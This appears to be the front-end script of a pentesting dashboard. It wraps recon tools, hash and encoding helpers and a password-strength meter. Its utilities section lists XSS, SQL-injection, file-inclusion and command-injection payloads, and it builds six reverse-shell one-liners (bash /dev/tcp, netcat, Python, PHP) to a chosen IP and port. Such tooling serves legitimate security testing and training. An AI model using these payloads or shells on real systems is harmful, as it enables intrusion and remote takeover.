// Initialize Lucide Icons
lucide.createIcons();

// State
let socket;
let isConnected = false;

// DOM Elements
const viewDashboard = document.getElementById('view-dashboard');
const views = document.querySelectorAll('.tool-view');
const navItems = document.querySelectorAll('.nav-item');
const pageTitle = document.getElementById('page-title');
const backendStatus = document.getElementById('backend-status');

// Init
function init() {
    setupNavigation();
    setupSocket();
    setupHashEvents();
    generatePayloads();
    generateRevShell();
}

// Navigation
function setupNavigation() {
    navItems.forEach(item => {
        item.addEventListener('click', (e) => {
            e.preventDefault();
            const target = item.getAttribute('data-target');
            
            // Update active state
            navItems.forEach(n => n.classList.remove('active'));
            item.classList.add('active');
            
            // Update Title
            pageTitle.textContent = item.textContent.trim();
            
            // Show target view
            views.forEach(v => v.classList.remove('active'));
            document.getElementById(`view-${target}`).classList.add('active');
        });
    });
}

// Socket.IO
function setupSocket() {
    socket = io();

    socket.on('connect', () => {
        isConnected = true;
        backendStatus.textContent = 'Connected (Online)';
        backendStatus.style.color = 'var(--color-ok)';
    });

    socket.on('disconnect', () => {
        isConnected = false;
        backendStatus.textContent = 'Disconnected (Offline)';
        backendStatus.style.color = 'var(--color-error)';
    });

    socket.on('out', (msg) => {
        const { tool, type, data } = msg;
        appendTerminal(tool, data, type);
    });
}

// Tool Execution
function runTool(tool) {
    if (!isConnected) {
        alert('Backend is not connected!');
        return;
    }

    const term = document.getElementById(`term-${tool}`);
    const status = document.getElementById(`status-${tool}`);
    
    // UI Update
    term.innerHTML = '';
    status.className = 'terminal-status running';

    // Gather data based on tool
    let data = {};
    if (tool === 'nmap') {
        data.target = document.getElementById('nmap-target').value;
        data.mode = document.getElementById('nmap-mode').value;
    } else if (tool === 'gobuster') {
        data.target = document.getElementById('gobuster-target').value;
        data.mode = document.getElementById('gobuster-mode').value;
        data.wordlist = document.getElementById('gobuster-wordlist').value;
    } else if (tool === 'dns') {
        data.target = document.getElementById('dns-target').value;
    } else if (tool === 'whois') {
        data.target = document.getElementById('whois-target').value;
    } else if (tool === 'headers') {
        data.target = document.getElementById('headers-target').value;
    } else if (tool === 'ssl') {
        data.target = document.getElementById('ssl-target').value;
        data.port = document.getElementById('ssl-port').value;
    }

    if (!data.target) {
        appendTerminal(tool, '[!] Target cannot be empty', 'error');
        status.className = 'terminal-status error';
        return;
    }

    // Emit event
    socket.emit(tool, data);
}

// Terminal UI
function appendTerminal(tool, text, type = 'output') {
    const term = document.getElementById(`term-${tool}`);
    if (!term) return;

    const line = document.createElement('div');
    line.className = `log-line log-${type}`;
    
    // HTML escape
    const escaped = text.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
    line.innerHTML = escaped;
    
    term.appendChild(line);
    term.scrollTop = term.scrollHeight;

    // Update status dot if done or error
    if (type === 'done') {
        document.getElementById(`status-${tool}`).className = 'terminal-status done';
    } else if (type === 'error') {
        document.getElementById(`status-${tool}`).className = 'terminal-status error';
    }
}

function clearTerminal(tool) {
    document.getElementById(`term-${tool}`).innerHTML = '';
    document.getElementById(`status-${tool}`).className = 'terminal-status';
}

// ── CRYPTO TOOLS ─────────────────────────────────────────

function setupHashEvents() {
    const input = document.getElementById('hash-input');
    if (!input) return;
    
    input.addEventListener('input', () => {
        const text = input.value;
        if (!text) {
            document.getElementById('hash-md5').value = '';
            document.getElementById('hash-sha1').value = '';
            document.getElementById('hash-sha256').value = '';
            document.getElementById('hash-sha512').value = '';
            return;
        }
        
        document.getElementById('hash-md5').value = CryptoJS.MD5(text).toString();
        document.getElementById('hash-sha1').value = CryptoJS.SHA1(text).toString();
        document.getElementById('hash-sha256').value = CryptoJS.SHA256(text).toString();
        document.getElementById('hash-sha512').value = CryptoJS.SHA512(text).toString();
    });
}

function doEncode(type, isEncode) {
    const input = document.getElementById('encode-input').value;
    const output = document.getElementById('encode-output');
    
    if (!input) {
        output.value = '';
        return;
    }
    
    try {
        if (type === 'b64') {
            output.value = isEncode 
                ? btoa(unescape(encodeURIComponent(input)))
                : decodeURIComponent(escape(atob(input)));
        } else if (type === 'url') {
            output.value = isEncode ? encodeURIComponent(input) : decodeURIComponent(input);
        } else if (type === 'hex') {
            if (isEncode) {
                output.value = Array.from(input).map(c => c.charCodeAt(0).toString(16).padStart(2, '0')).join('');
            } else {
                const hex = input.toString();
                let str = '';
                for (let i = 0; i < hex.length; i += 2) {
                    str += String.fromCharCode(parseInt(hex.substr(i, 2), 16));
                }
                output.value = str;
            }
        }
    } catch (e) {
        output.value = `Error: ${e.message}`;
    }
}

// Password Strength
document.getElementById('pwd-input')?.addEventListener('input', (e) => {
    const pwd = e.target.value;
    const strengthEl = document.getElementById('pwd-strength');
    const entropyEl = document.getElementById('pwd-entropy');
    const timeEl = document.getElementById('pwd-time');
    const term = document.getElementById('term-pwd');
    
    if (!pwd) {
        strengthEl.textContent = '-';
        entropyEl.textContent = '0 bits';
        timeEl.textContent = '-';
        term.innerHTML = '';
        return;
    }

    let charset = 0;
    let log = [];
    
    if (/[a-z]/.test(pwd)) { charset += 26; log.push('[+] Contains lowercase letters'); }
    if (/[A-Z]/.test(pwd)) { charset += 26; log.push('[+] Contains uppercase letters'); }
    if (/[0-9]/.test(pwd)) { charset += 10; log.push('[+] Contains numbers'); }
    if (/[^a-zA-Z0-9]/.test(pwd)) { charset += 32; log.push('[+] Contains special characters'); }
    
    const entropy = Math.log2(Math.pow(charset, pwd.length));
    entropyEl.textContent = `${entropy.toFixed(1)} bits`;
    
    let strength = 'Weak';
    let color = 'var(--color-error)';
    if (entropy > 80) { strength = 'Very Strong'; color = 'var(--color-ok)'; }
    else if (entropy > 60) { strength = 'Strong'; color = 'var(--color-info)'; }
    else if (entropy > 40) { strength = 'Medium'; color = 'var(--color-warning)'; }
    
    strengthEl.textContent = strength;
    strengthEl.style.color = color;
    
    // Estimate (assuming 100B hashes/sec like a decent GPU rig)
    const guesses = Math.pow(2, entropy);
    const seconds = guesses / 1e11;
    let timeStr = seconds < 1 ? '< 1 second' : 
                  seconds < 60 ? `${seconds.toFixed(0)} seconds` :
                  seconds < 3600 ? `${(seconds/60).toFixed(1)} minutes` :
                  seconds < 86400 ? `${(seconds/3600).toFixed(1)} hours` :
                  seconds < 31536000 ? `${(seconds/86400).toFixed(1)} days` :
                  `${(seconds/31536000).toFixed(0)} years`;
    
    timeEl.textContent = timeStr;
    
    term.innerHTML = log.map(l => `<div class="log-line log-info">${l}</div>`).join('') +
                     `<div class="log-line"><br>Length: ${pwd.length} chars</div>` +
                     `<div class="log-line">Charset size: ${charset}</div>`;
});

// ── UTILITIES ────────────────────────────────────────────

function generatePayloads() {
    const type = document.getElementById('payload-type')?.value;
    const term = document.getElementById('term-payloads');
    if (!term) return;

    const payloads = {
        'xss': [
            '<script>alert(1)</script>',
            '"><script>alert(1)</script>',
            '<img src=x onerror=alert(1)>',
            '<svg/onload=alert(1)>',
            'javascript:alert(1)'
        ],
        'sqli': [
            "' OR '1'='1",
            "1' OR '1'='1'--",
            "' UNION SELECT NULL,NULL--",
            "admin' --",
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--"
        ],
        'lfi': [
            '../../../../../../../../etc/passwd',
            'php://filter/convert.base64-encode/resource=index.php',
            '/etc/passwd%00',
            'C:\\Windows\\System32\\drivers\\etc\\hosts'
        ],
        'cmd': [
            '; id',
            '| id',
            '`id`',
            '$(id)',
            '& ping -c 1 127.0.0.1 &'
        ]
    };

    term.innerHTML = payloads[type || 'xss'].map(p => 
        `<div class="log-line" style="margin-bottom:8px; padding:8px; background:var(--bg-main); border:1px solid var(--border); border-radius:4px;">${p.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;")}</div>`
    ).join('');
}

function generateRevShell() {
    const ip = document.getElementById('rs-ip')?.value || '10.10.10.10';
    const port = document.getElementById('rs-port')?.value || '4444';
    const term = document.getElementById('term-revshell');
    if (!term) return;

    const shells = [
        { name: 'Bash -i', cmd: `bash -i >& /dev/tcp/${ip}/${port} 0>&1` },
        { name: 'Bash 196', cmd: `0<&196;exec 196<>/dev/tcp/${ip}/${port}; sh <&196 >&196 2>&196` },
        { name: 'Netcat (nc -e)', cmd: `nc -e /bin/sh ${ip} ${port}` },
        { name: 'Netcat (mkfifo)', cmd: `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc ${ip} ${port} >/tmp/f` },
        { name: 'Python 3', cmd: `python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'` },
        { name: 'PHP', cmd: `php -r '$sock=fsockopen("${ip}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'` }
    ];

    term.innerHTML = shells.map(s => 
        `<div style="margin-bottom:12px;">
            <div style="color:var(--text-muted); font-size:12px; margin-bottom:4px;">${s.name}</div>
            <div style="padding:10px; background:var(--bg-main); border:1px solid var(--border); border-radius:4px; font-family:var(--font-mono); word-break:break-all;">${s.cmd.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;")}</div>
        </div>`
    ).join('');
}

// Start
init();
